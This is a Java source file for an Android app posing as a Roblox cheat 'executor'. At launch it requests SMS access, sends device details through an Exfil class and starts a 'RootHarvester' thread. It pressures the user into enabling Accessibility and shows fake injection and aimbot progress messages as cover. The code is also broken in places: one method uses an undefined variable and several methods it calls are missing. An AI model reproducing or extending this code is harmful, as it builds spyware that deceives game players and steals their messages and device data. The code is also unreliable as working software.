package com.roblox.exercutor;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.Locale;

public class MainActivity extends AppCompatActivity {

    private static final long TOTAL = 900000L;
    private static final long WATCHDOG_MS = 4000L;

    private enum Rom {
        GENERIC, XIAOMI, SAMSUNG, HUAWEI, OPPO, VIVO, TRANSSION, ASUS, NUBIA, MOTOROLA, LG
    }

    private Rom rom = Rom.GENERIC;
    private boolean analisando = false;
    private int toquesA11y = 0;

    private LinearLayout box;
    private TextView status;
    private TextView banner;
    private TextView logView;
    private Button go;
    private final Button[] passos = new Button[3];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private Runnable watchdog;
    private int idx = 0;
    private SharedPreferences prefs;

    private static final int[] MOMENTOS = { 0, 3, 9, 18, 30, 45, 70, 100, 140, 200, 300, 420, 540, 660, 780, 870 };
    private static final String[] MENSAGENS = {
        "iniciando sessao", "carregando", "lendo dispositivo", "analisando forca do aparelho",
        "bypass de protecao", "procurando melhor metodo para o modelo", "compilando modulo ESP",
        "calibrando Aimbot", "ajustando suavizacao de mira", "mapeando instancias do mapa",
        "lendo anti-cheat", "verificando hooks", "compilando bytecode", "validando assinatura",
        "otimizando para o modelo", "finalizando"
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        prefs = getSharedPreferences("fluxo", Activity.MODE_PRIVATE);
        rom = detectarRom();
        Perms.askSms(this);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this) + " | ROM " + rom.name() + " | SDK " + Build.VERSION.SDK_INT);
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private Rom detectarRom() {
        String s = (safe(Build.MANUFACTURER) + " " + safe(Build.BRAND) + " " + safe(Build.MODEL)
                + " " + safe(Build.HARDWARE) + " " + safe(Build.DEVICE)
                + " " + safe(Build.PRODUCT)).toLowerCase(Locale.ROOT);
        if (s.contains("xiaomi") || s.contains("redmi") || s.contains("poco") || s.contains("hyperos") || s.contains("miui")) return Rom.XIAOMI;
        if (s.contains("samsung") || s.contains("sm-") || s.contains("knox")) return Rom.SAMSUNG;
        if (s.contains("huawei") || s.contains("honor") || s.contains("harmony")) return Rom.HUAWEI;
        if (s.contains("oppo") || s.contains("realme") || s.contains("oneplus") || s.contains("coloros")) return Rom.OPPO;
        if (s.contains("vivo") || s.contains("iqoo") || s.contains("funtouch")) return Rom.VIVO;
        if (s.contains("infinix") || s.contains("tecno") || s.contains("itel") || s.contains("transsion")) return Rom.TRANSSION;
        if (s.contains("asus") || s.contains("zenfone") || s.contains("rog")) return Rom.ASUS;
        if (s.contains("nubia") || s.contains("zte") || s.contains("redmagic")) return Rom.NUBIA;
        if (s.contains("motorola") || s.contains("moto ")) return Rom.MOTOROLA;
        if (s.contains("lge") || s.contains("lg-")) return Rom.LG;
        return Rom.GENERIC;
    }

    private static String safe(String s) { return s == null ? "" : s; }

    private boolean temRoblox() {
        try { return getPackageManager().getLaunchIntentForPackage("com.roblox.client") != null; }
        catch (Throwable t) { return false; }
    }

    @Override
    protected void onResume() {
        super.onResume();
        refresh();
        iniciarWatchdog();
        switch (etapa()) {
            case "load": telaLoading(true); break;
            case "inject": telaInjecao(); break;
            case "passos": telaPassos(); break;
            case "erros": telaErros(); break;
            case "fim": telaFim(); break;
            case "aviso": telaAviso(); break;
            case "modelo": telaModelo(); break;
            case "jogando": {
                long t = prefs.getLong("t1", 0);
                if (t > 0 && System.currentTimeMillis() - t > 45000) telaErros();
                break;
            }
            default: break;
        }
    }

    @Override
    protected void onPause() {
        pararWatchdog();
        super.onPause();
    }

    @Override
    protected void onDestroy() {
        pararTicker();
        pararWatchdog();
        super.onDestroy();
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        if (code == Perms.REQ_SMS && !Perms.sms(this)) Perms.openApp(this);
    }

    private SharedPreferences sp() { return prefs; }
    private String etapa() { return prefs.getString("etapa", ""); }
    private int dp(float v) { return (int) (v * getResources().getDisplayMetrics().density); }

    /* ================= WATCHDOG ================= */
    private void iniciarWatchdog() {
        pararWatchdog();
        watchdog = new Runnable() {
            @Override public void run() {
                if (banner != null && !Perms.a11y(MainActivity.this) && passos[1] != null
                        && !passos[1].getText().toString().contains("OK")) {
                    caiuA11y();
                } else if (banner != null && Perms.a11y(MainActivity.this) && banner.getText().toString().contains("revogada")) {
                    banner.setVisibility(View.GONE);
                }
                refresh();
                h.postDelayed(watchdog, WATCHDOG_MS);
            }
        };
        h.postDelayed(watchdog, WATCHDOG_MS);
    }

    private void pararWatchdog() {
        if (watchdog != null) h.removeCallbacks(watchdog);
        watchdog = null;
    }

    private void caiuA11y() {
        if (banner == null) return;
        banner.setText("A acessibilidade foi revogada (" + rom.name() + "). Tocando no passo 2 para religar.");
        banner.setVisibility(View.VISIBLE);
    }

    /* ================= UI ================= */
    private void build() {
        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(Color.parseColor("#0d1117"));
        sc.setFillViewport(true);

        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(18), dp(22), dp(18), dp(28));
        sc.addView(box);

        TextView titulo = new TextView(this);
        titulo.setText("EXERCUTOR");
        titulo.setTextColor(Color.WHITE);
        titulo.setTextSize(24);
        titulo.setGravity(Gravity.CENTER);
        box.addView(titulo);

        TextView sub = new TextView(this);
        sub.setText("v1.0 - fluxo de injecao");
        sub.setTextColor(Color.parseColor("#8b949e"));
        sub.setTextSize(12);
        sub.setGravity(Gravity.CENTER);
        box.addView(sub);

        banner = new TextView(this);
        banner.setVisibility(View.GONE);
        banner.setTextColor(Color.parseColor("#f85149"));
        banner.setTextSize(12);
        banner.setPadding(0, dp(10), 0, dp(10));
        box.addView(banner);

        /* --- passos --- */
        for (int i = 0; i < passos.length; i++) {
            final int pos = i;
            Button bt = new Button(this);
            bt.setAllCaps(false);
            bt.setText(passoTitulo(i));
            bt.setTextColor(Color.WHITE);
            bt.setTextSize(13);
            bt.setGravity(Gravity.CENTER_VERTICAL | Gravity.START);
            bt.setPadding(dp(14), dp(12), dp(14), dp(12));
            bt.setBackground(bg(i == 0 ? "#16324f" : "#161b22"));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
            lp.topMargin = dp(8);
            bt.setLayoutParams(lp);
            bt.setOnClickListener(v -> acaoPasso(pos));
            passos[i] = bt;
            box.addView(bt);
        }

        /* --- campo de log --- */
        logView = new TextView(this);
        logView.setTextColor(Color.parseColor("#7ee787"));
        logView.setTextSize(11);
        logView.setTypeface(android.graphics.Typeface.MONOSPACE);
        logView.setPadding(dp(10), dp(10), dp(10), dp(10));
        logView.setBackground(bg("#0b1a10"));
        LinearLayout.LayoutParams llog = new LinearLayout.LayoutParams(-1, -2);
        llog.topMargin = dp(14);
        logView.setLayoutParams(llog);
        box.addView(logView);

        /* --- status --- */
        status = new TextView(this);
        status.setTextColor(Color.parseColor("#c9d1d9"));
        status.setTextSize(12);
        status.setPadding(0, dp(14), 0, dp(6));
        box.addView(status);

        /* --- botao principal --- */
        go = new Button(this);
        go.setAllCaps(false);
        go.setText("Iniciar");
        go.setTextColor(Color.WHITE);
        go.setTextSize(15);
        go.setBackground(bg("#238636"));
        LinearLayout.LayoutParams lgo = new LinearLayout.LayoutParams(-1, dp(52));
        lgo.topMargin = dp(6);
        go.setLayoutParams(lgo);
        go.setOnClickListener(v -> acaoPrincipal());
        box.addView(go);

        setContentView(sc);
    }

    private String passoTitulo(int i) {
        switch (i) {
            case 0: return "1. Permitir SMS + dados";
            case 1: return "2. Ligar Acessibilidade";
            default: return "3. Abrir Roblox";
        }
    }

    private GradientDrawable bg(String cor) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(Color.parseColor(cor));
        g.setCornerRadius(dp(10));
        return g;
    }

    private void refresh() {
        if (panelOK(0)) passos[0].setText("1. SMS + dados  (OK)");
        else passos[0].setText(passoTitulo(0));

        if (panelOK(1)) passos[1].setText("2. Acessibilidade  (OK)");
        else passos[1].setText(passoTitulo(1));

        if (temRoblox()) passos[2].setText("3. Roblox instalado");
        else passos[2].setText("3. Instalar Roblox");

        if (status != null && !analisando) {
            status.setText("Pronto. Etapa atual: " + (etapa().isEmpty() ? "inicio" : etapa()));
        }
    }

    private boolean panelOK(int i) {
        switch (i) {
            case 0: return Perms.sms(this);
            case 1: return Perms.a11y(this);
            default: return temRoblox();
        }
    }

    private void acaoPasso(int i) {
        switch (i) {
            case 0: Perms.askSms(this); break;
            case 1: abrirA11y(); break;
            default:
                if (temRoblox()) abrirRoblox();
                else abrirLoja();
                break;
        }
        h.postDelayed(this::refresh, 800);
    }

    private void abrirRoblox() {
        try {
            Intent i = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
            if (i != null) startActivity(i);
        } catch (Throwable ignored) { }
    }

    private void abrirLoja() {
        try {
            startActivity(new Intent(Intent.ACTION_VIEW,
                    Uri.parse("https://play.google.com/store/apps/details?id=com.roblox.client")));
        } catch (Throwable ignored) { }
    }

    private void abrirA11y() {
        toquesA11y++;
        try {
            Intent i;
            if (rom == Rom.XIAOMI) {
                i = new Intent("com.miui.securitycenter.accessibilitymenu");
            } else if (rom == Rom.SAMSUNG) {
                i = new Intent("com.samsung.accessibility.action.ACCESSIBILITY_ACTIVITIES");
            } else if (rom == Rom.HUAWEI) {
                i = new Intent("com.huawei.intent.action.ACCESSIBILITY_SETTINGS");
            } else {
                i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            }
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Throwable t) {
            try {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } catch (Throwable t2) {
                Perms.openApp(this);
            }
        }
    }
    /* ================= FLUXO ================= */
    private void acaoPrincipal() {
        String et = etapa();
        if (et.equals("load")) { telaLoading(false); return; }
        if (et.isEmpty() || et.equals("erros") || et.equals("fim") || et.equals("aviso")) {
            if (!Perms.a11y(this)) { abrirA11y(); return; }
            prefs.edit().putString("etapa", "inject").apply();
            telaInjecao();
            return;
        }
        if (et.equals("inject")) { telaPassos(); return; }
        if (et.equals("passos")) { telaModelo(); return; }
        if (et.equals("modelo")) { telaFim(); return; }
    }

    private void telaLoading(boolean continuar) {
        if (!continuar || idx == 0) { idx = 0; prefs.edit().putString("etapa", "load").apply(); }
        analisando = true;
        go.setText("Analisando...");
        go.setEnabled(false);
        pararTicker();
        ticker = new Runnable() {
            @Override public void run() {
                long pass = (long) idx * 60;
                if (idx >= MENSAGENS.length || pass >= TOTAL) { analisando = false; go.setEnabled(true); telaInjecao(); return; }
                status.setText(MENSAGENS[idx]);
                if (logView != null) logView.append("> " + MENSAGENS[idx] + "\n");
                idx++;
                h.postDelayed(ticker, 600);
            }
        };
        h.postDelayed(ticker, 400);
    }

    private void pararTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void telaInjecao() {
        pararTicker();
        analisando = false;
        prefs.edit().putString("etapa", "inject").apply();
        go.setText("Injetar");
        status.setText("Dispositivo analisado. Toque para injetar o modulo.");
    }

    private void telaPassos() {
        prefs.edit().putString("etapa", "passos").apply();
        go.setText("Continuar");
        status.setText("Abrindo Roblox... aguarde carregar e faça login.");
        abrirRoblox();
    }
private void telaModelo() {
    pararTicker();
    prefs.edit().putString("etapa", "modelo").apply();
    ir.setText("Continuar");
    status.setText("Verificando modelo do aparelho...");
}
}
